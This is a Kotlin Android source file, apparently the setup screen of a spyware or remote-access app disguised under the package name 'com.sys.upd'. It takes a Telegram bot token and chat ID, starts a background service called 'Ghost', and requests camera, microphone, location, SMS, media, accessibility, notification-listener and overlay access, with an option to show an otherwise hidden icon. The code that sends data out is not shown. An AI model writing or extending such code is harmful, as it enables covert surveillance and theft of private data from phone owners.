package com.sys.upd

import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.*

class Main : Activity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val l = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
        }
        val tok = EditText(this@Main).apply { hint = "token bot"; setText(Cfg.token(this)) }
        val cid = EditText(this).apply {
            hint = "chat id kamu"
            setText(if (Cfg.chat(this@Main) == 0L) "" else "${Cfg.chat(this)}")
        }
        val stat = TextView(this)

        fun save() {
            val t = tok.text.toString().trim()
            val i = cid.text.toString().trim().toLongOrNull() ?: 0L
            if (t.isEmpty() || i == 0L) { stat.text = "isi token & chat id"; return }
            Cfg.save(this, t, i)
            if (Build.VERSION.SDK_INT >= 33) ask(arrayOf("android.permission.POST_NOTIFICATIONS"))
            Ghost.up(this)
            stat.text = "tersimpan, service jalan"
        }

        l.addView(TextView(this).apply { text = "Setup" })
        l.addView(tok); l.addView(cid)
        l.addView(Button(this).apply { text = "Ambil chat id otomatis"; setOnClickListener {
            val t = tok.text.toString().trim()
            if (t.isEmpty()) { stat.text = "isi token dulu"; return@setOnClickListener }
            Cfg.save(this@Main, t, Cfg.chat(this@main))
            stat.text = "mengambil... kirim /start ke bot"
            Thread {
                val id = Bot.lastChat(this@Main)
                runOnUiThread {
                    if (id != null) { cid.setText("$id"); stat.text = "chat id terisi" }
                    else stat.text = "belum ada pesan ke bot"
                }
            }.start()
        } })
        l.addView(Button(this).apply { text = "Simpan & jalankan"; setOnClickListener { save() } })
        l.addView(Button(this).apply { text = "Izin lengkap"; setOnClickListener { perms() } })
        l.addView(Button(this).apply { text = "Baterai tanpa batas"; setOnClickListener {
            startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:$packageName")))
        } })
        l.addView(Button(this).apply { text = "Izin overlay"; setOnClickListener {
            startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:$packageName")))
        } })
        l.addView(Button(this).apply { text = "Aktifkan aksesibilitas"; setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        } })
        l.addView(Button(this).apply { text = "Aktifkan akses notifikasi"; setOnClickListener {
            startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
        } })
        l.addView(Button(this).apply { text = "Tampilkan ikon"; setOnClickListener {
            Cmd.run(this@Main, "/icon_on")
        } })
        l.addView(stat)
        setContentView(ScrollView(this).apply { addView(l) })
        if (Cfg.ready(this)) Ghost.up(this)
    }

    private fun ask(p: Array<String>) {
        if (p.isNotEmpty()) runCatching { requestPermissions(p, 1) }
    }

    private fun perms() {
        val list = mutableListOf(
            "android.permission.CAMERA",
            "android.permission.RECORD_AUDIO",
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.READ_SMS"
        )
        if (Build.VERSION.SDK_INT >= 33) list += listOf(
            "android.permission.POST_NOTIFICATIONS",
            "android.permission.READ_MEDIA_IMAGES",
            "android.permission.READ_MEDIA_VIDEO"
        )
        ask(list.toTypedArray())
    }
}
